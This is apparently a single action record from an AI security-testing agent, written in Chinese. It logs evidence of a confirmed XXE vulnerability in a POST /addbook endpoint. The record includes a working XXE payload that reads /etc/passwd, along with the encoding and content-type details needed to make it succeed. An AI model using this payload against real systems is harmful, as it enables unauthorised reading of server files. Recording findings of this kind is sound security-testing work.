# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: XXE确认成功，记录证据后上报风险并收口

## Params

```json
{"@action":"output_evidence","evidence":"## XXE外部实体注入已确认\n\n- 接口：POST /addbook\n- 参数：xml（form-urlencoded，需对XML中的\u0026进行%26编码）\n- Payload：`\u003c!DOCTYPE foo [\u003c!ENTITY xxe SYSTEM \"file:///etc/passwd\"\u003e]\u003e\u003cBook\u003e\u003cTitle\u003e\u0026xxe;\u003c/Title\u003e...\u003c/Book\u003e`\n- 观测：响应体 `\u003cTitle\u003e` 字段回显完整 /etc/passwd 内容（root:x:0:0...），状态码 200\n- 对照：基线合法XML回显原始Title值（Test Book），无文件内容\n- 结论：XXE in-band 确认存在，file:// 协议可用，XML解析器未禁用外部实体\n\n### 技术细节\n- Content-Type 必须为 application/x-www-form-urlencoded（text/xml 返回 400）\n- XML中 `\u0026` 必须编码为 `%26`，否则 form-urlencoded 解析器将 `\u0026xxe;` 的 `\u0026` 视为参数分隔符导致XML截断","human_readable_thought":"XXE确认成功，记录证据后上报风险并收口","identifier":"xxe_confirmed"}
```

